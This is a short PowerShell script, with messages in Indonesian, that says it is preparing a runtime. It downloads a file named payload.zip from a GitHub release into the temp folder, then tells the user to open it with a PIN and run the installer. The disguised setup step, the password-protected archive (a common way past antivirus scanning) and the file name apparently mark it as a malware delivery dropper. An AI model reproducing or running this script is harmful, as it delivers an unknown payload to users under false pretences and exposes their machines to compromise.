$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-y0.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/josephxaanaai/peroxy-y0/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
